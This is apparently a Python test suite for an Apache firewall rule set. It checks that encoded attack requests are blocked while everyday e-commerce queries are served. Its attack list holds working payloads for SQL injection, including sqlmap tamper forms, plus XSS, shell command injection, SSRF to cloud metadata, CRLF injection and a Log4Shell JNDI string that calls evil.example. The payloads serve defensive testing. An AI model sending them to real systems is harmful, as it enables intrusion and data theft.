# SPDX-License-Identifier: GPL-3.0-or-later
"""Recette V0.4.16 : Firewall Rules by SmallGuard, Apache Decode et recommandations de la revue."""
import http.client
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from urllib.parse import quote

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'app'))
import sg8g

RAW = (ROOT / 'app' / '8g.rules').read_text(encoding='ascii')
APACHE = shutil.which('apache2')
FULL = list(sg8g.DEFAULT_OPTIONS) + ['sg_injections', 'apache_decode']


def enc(value):
    """Encodage d'un navigateur : tout sauf alphanumériques et -._~."""
    return quote(value, safe='-._~')


# (libellé, chemin, User-Agent facultatif) : 403 attendu avec toutes les options.
ATTAQUES = [
    ('sleep encodé', '/?id=1+and+%73leep(5)', None),
    ('passthru encodé (8G décodé)', '/?c=%70assthru(%27id%27)', None),
    ('allow_url_include encodé (8G décodé)', '/?a=allow%5Furl%5Finclude%3D1', None),
    ("tautologie ' OR '1'='1", '/?id=1%27%20OR%20%271%27=%271', None),
    ('information_schema', '/?id=1+and+1=(select+table_name+from+information_schema.tables)', None),
    ('<img onerror>', '/?q=%3Cimg%20src=x%20onerror=alert(1)%3E', None),
    ('<details ontoggle>', '/?q=' + enc('<details open ontoggle=alert(1)>'), None),
    ('$(id)', '/?x=$(id)', None),
    ('`id`', '/?x=%60id%60', None),
    ('/bin/sh, barres encodées', '/?c=' + enc(';/bin/sh -c id'), None),
    ('objet PHP sérialisé', '/?data=' + enc('O:8:"stdClass":1:{s:1:"a";i:1;}'), None),
    ('<?php', '/?c=' + enc('<?php echo 1; ?>'), None),
    ('phar:// encodé', '/?f=phar%3A%2F%2Fuploads%2Fx.jpg', None),
    ('{{7*7}}', '/?name=' + enc('{{7*7}}'), None),
    ('SSRF métadonnées cloud', '/?url=' + enc('http://169.254.169.254/latest/meta-data/'), None),
    ('CRLF Location', '/?next=%0aLocation:%20https://evil.example', None),
    ('contournement %zz', '/?id=1+and+%73leep(5)&pad=%zz', None),
    # Charges réelles de sqlmap 1.10 (aveugle booléen, tampers de contournement).
    ('sqlmap booléen numérique', '/?id=1%20AND%204115=4115', None),
    ('sqlmap booléen chaîne', "/?q=robe%25'%20AND%209882=9882%20AND%20'pjHF%25'='pjHF", None),
    ('tamper space2comment', '/?id=1/**/AND/**/4115=4115', None),
    ('tamper between', '/?id=1%20AnD%204115%20NOT%20BETWEEN%200%20AND%204114', None),
    ('tamper symboliclogical', '/?id=1%20%26%26%201=1', None),
    ('tamper space2dash', '/?id=1%20AND--x%0a4115=4115', None),
    ('tamper versionedkeywords', '/?id=1%20/*!50000AND*/%201=1', None),
    ('sous-requête', '/?id=1%20AND%20(SELECT%201%20FROM%20users)', None),
    ('CASE WHEN', '/?id=1%20AND%20CASE%20WHEN%201=1%20THEN%201%20ELSE%200%20END', None),
    ('ORDER BY commenté', '/?id=1%20ORDER%20BY%203--%20-', None),
    ('Nuclei', '/', 'Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))'),
    ('ffuf', '/', 'Fuzz Faster U Fool v2.1.0-dev'),
    ('Log4Shell (User-Agent)', '/', '${jndi:ldap://evil.example/a}'),
    ('installateur WordPress', '/wp-admin/install.php', None),
    ('gabarit .tpl', '/themes/x/templates/index.tpl', None),
    ('config.php.dist', '/config.php.dist', None),
]
# Trafic légitime : jamais 403, même avec toutes les options.
LEGITIMES = [
    ('robe d’été', '/?s=' + enc("robe d'été")), ('AT&T', '/?s=' + enc('AT&T')),
    ('C++ & Java', '/?s=' + enc('C++ & Java')), ('prix < 100 €', '/?s=' + enc('prix < 100 €')),
    ('taille > 40', '/?s=' + enc('taille > 40')), ('50 % de réduction', '/?s=' + enc('50 % de réduction')),
    ('sleep mask', '/?s=sleep+mask'), ('system of a down', '/?s=system+of+a+down'),
    ('include tax', '/?s=include+tax'), ('or rose', '/?s=' + enc('bague "or rose" = cadeau')),
    ("l'or et l'argent", '/?s=' + enc("l'or et l'argent")), ('emoji <3', '/?msg=' + enc('merci <3')),
    ('adresse multiligne', '/?address=' + enc("12 rue de l'Église\n75000 Paris")),
    ('message ponctué', '/?msg=' + enc('Bonjour, (urgent) ; merci ! "ref" 12')),
    ('JSON filtres', '/?filters=' + enc('{"color":["red","blue"],"size":"M"}')),
    ('jeton base64', '/?sig=' + enc('AbC+d/eF==')),
    ('redirect_to', '/?redirect_to=' + enc('https://test.local/wp-admin/') + '&reauth=1'),
    ('_wp_http_referer', '/?_wp_http_referer=' + enc('/wp-admin/edit.php?post_type=product')),
    ('URL YouTube', '/?url=' + enc('https://www.youtube.com/watch?v=dQw4w9WgXcQ&t=42s')),
    ('facettes PrestaShop', '/?q=' + enc('Couleur-Rouge/Taille-M')),
    ('retour PayPal', '/?wc-api=WC_Gateway_Paypal&tx=8AB1&cm=' + enc('{"order_id":12}') + '&sig=' + enc('a+b/c==')),
    ('UTM', '/?utm_campaign=' + enc('black-friday_2026 -50%') + '&fbclid=IwAR0abc'),
    ('taille 38 or 40', '/?s=' + enc('taille 38 or 40')), ('select edition (2026)', '/?s=' + enc('select edition (2026)')),
    ('promo 1+1 offert', '/?s=' + enc('promo 1+1 offert')), ('v2.0 || beta', '/?s=' + enc('v2.0 || beta')),
    ('Android 14 = top', '/?s=' + enc('Android 14 = top')), ('order by price', '/?s=' + enc('order by price')),
    ('chemin relatif', '/?path=' + enc('docs/guide.pdf')), ('heure', '/?time=' + enc('12:30')),
]


class Configuration(unittest.TestCase):
    def test_reglages_par_defaut(self):
        options = sg8g.DEFAULT_OPTIONS
        self.assertIn('sg_core', options)
        self.assertIn('sg_injections', options)  # V0.4.18 : actives par défaut (sqlmap)
        self.assertIn('cms', options)            # V0.4.21 : WordPress et PrestaShop pour tous
        self.assertNotIn('apache_decode', options)
        index = (ROOT / 'panel' / 'index.php').read_text(encoding='utf-8')
        php = re.search(r"\$sgDefaults = \[(.*?)\];", index, re.S).group(1)
        self.assertEqual(set(options), set(re.findall(r"'([a-z_]+)'", php)))

    def test_regles_selon_options(self):
        base = sg8g.render(RAW, list(sg8g.DEFAULT_OPTIONS))
        for ident in ('SG-SCANNER', 'SG-WRAPPER', 'SG-SOURCE', 'SG-WP-INSTALL', 'SG-ENCODING', 'SG-SQLI', 'SG-XSS'):
            self.assertIn('E=SG_RULE:' + ident + ',E=SG_MATCH:%0]', base)
        self.assertNotIn('Apache Decode', base)
        core = sg8g.render(RAW, [o for o in list(sg8g.DEFAULT_OPTIONS) if o != 'sg_injections'])
        for ident in ('SG-ENCODING', 'SG-SQLI', 'SG-XSS'):
            self.assertNotIn('E=SG_RULE:' + ident + ',E=SG_MATCH:%0]', core)
        decode_only = sg8g.render(RAW, ['apache_decode'])
        self.assertIn('E=SG_RULE:SG-ENCODING,E=SG_MATCH:%0]', decode_only)
        self.assertNotIn('E=SG_RULE:SG-SQLI,E=SG_MATCH:%0]', decode_only)
        self.assertIn('# 8G-QS-003 décodé', decode_only)
        for skipped in sg8g.APACHE_DECODE_SKIP:
            self.assertNotIn('# ' + skipped + ' décodé', decode_only)
        full = sg8g.render(RAW, FULL)
        for ident, _ in sg8g.SG_INJECTIONS:
            self.assertIn('E=SG_RULE:' + ident + ',E=SG_MATCH:%0]', full)

    def test_syntaxe_et_comptes(self):
        full = sg8g.render(RAW, FULL, exceptions=[{'rule': 'SG-SQLI', 'method': 'GET', 'path': '/recherche'}])
        self.assertLess(max(len(line) for line in full.splitlines()), 8000)
        for line in full.splitlines():
            if line.startswith('RewriteCond expr'):
                inner = line[len('RewriteCond expr "'):-1]
                self.assertNotIn('"', inner)
        # Chaque [S=n] saute exactement les n RewriteRule de son bloc.
        lines = full.splitlines()
        count = int(re.search(r'REDIRECT_STATUS\} \.\nRewriteRule \^ - \[S=([0-9]+)\]', full).group(1))
        start = lines.index('RewriteRule ^ - [S=' + str(count) + ']') + 1
        self.assertEqual(count, sum(l.lstrip().startswith('RewriteRule ') for l in lines[start:]))
        self.assertIn('RewriteCond %{REQUEST_URI} ^/recherche$ [NC]', full)

    def test_barre_encodee_et_delimiteur(self):
        self.assertEqual('(?:/|%2f)bin(?:/|%2f)sh|[\\s/+]', sg8g.slash_or_2f('/bin/sh|[\\s/+]'))
        with self.assertRaises(ValueError):
            sg8g.expr_regex('a#b')
        self.assertEqual(r'\x22\x27', sg8g.expr_regex('"\''))

    def test_panneau(self):
        view = (ROOT / 'panel' / 'view.php').read_text(encoding='utf-8')
        self.assertIn("'smallguard' => ['Firewall Rules by SmallGuard'", view)
        for key in ('sg_core', 'sg_injections', 'apache_decode', 'cms'):
            self.assertIn("'" + key + "' => ['", view)
        self.assertIn('.sgw .sgw-section {', (ROOT / 'panel' / 'style.css').read_text(encoding='utf-8'))


@unittest.skipUnless(APACHE and Path('/usr/lib/apache2/modules/mod_mpm_event.so').is_file(), 'Apache Debian absent')
class ApacheReel(unittest.TestCase):
    """Toutes les options SmallGuard sur un Apache local : attaques bloquées, trafic légitime servi."""

    def test_attaques_et_trafic_legitime(self):
        with tempfile.TemporaryDirectory(prefix='sg8g-v056-') as td:
            tmp = Path(td); tmp.chmod(0o755)
            doc = tmp / 'htdocs'; doc.mkdir(); (doc / 'index.html').write_text('OK', encoding='ascii')
            log, err, pid = tmp / 'blocked.log', tmp / 'error.log', tmp / 'httpd.pid'
            original = sg8g.LOG; sg8g.LOG = log
            try:
                rules = sg8g.render(RAW, FULL, skipped_rules=sg8g.DEFAULT_SKIP_RULES)
            finally:
                sg8g.LOG = original
            conf = tmp / 'httpd.conf'
            conf.write_text(f'''ServerRoot "/etc/apache2"
ServerName localhost
Listen 127.0.0.1:18197
PidFile {pid}
ErrorLog {err}
LogLevel warn
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule rewrite_module /usr/lib/apache2/modules/mod_rewrite.so
LoadModule headers_module /usr/lib/apache2/modules/mod_headers.so
User www-data
Group www-data
<VirtualHost *:18197>
ServerName test.local
DocumentRoot "{doc}"
ErrorDocument 404 /index.html
<Directory "{doc}">
Require all granted
</Directory>
{rules}
</VirtualHost>
''')
            check = subprocess.run([APACHE, '-t', '-f', str(conf)], capture_output=True, text=True)
            self.assertEqual(0, check.returncode, check.stderr)
            proc = subprocess.Popen([APACHE, '-X', '-f', str(conf)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            def status(path, agent='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0 Safari/537.36'):
                c = http.client.HTTPConnection('127.0.0.1', 18197, timeout=3)
                c.putrequest('GET', path, skip_host=True, skip_accept_encoding=True)
                c.putheader('Host', 'test.local'); c.putheader('User-Agent', agent); c.endheaders()
                r = c.getresponse(); r.read(); c.close(); return r.status
            try:
                for _ in range(30):
                    try:
                        status('/'); break
                    except OSError:
                        time.sleep(.1)
                for label, path, agent in ATTAQUES:
                    with self.subTest(attaque=label):
                        self.assertEqual(403, status(path, agent) if agent else status(path))
                for label, path in LEGITIMES:
                    with self.subTest(legitime=label):
                        self.assertNotEqual(403, status(path))
                time.sleep(.2)
                content = log.read_text()
                for ident in ('SG-SQLI', 'SG-XSS', 'SG-RCE', 'SG-PHP', 'SG-SSTI', 'SG-SSRF', 'SG-CRLF',
                              'SG-ENCODING', 'SG-SCANNER', 'SG-WRAPPER', 'SG-WP-INSTALL', 'SG-SOURCE', '8G-QS-037'):
                    self.assertIn('|' + ident + '|', content)
            finally:
                proc.terminate(); proc.wait(timeout=5)


if __name__ == '__main__':
    unittest.main()
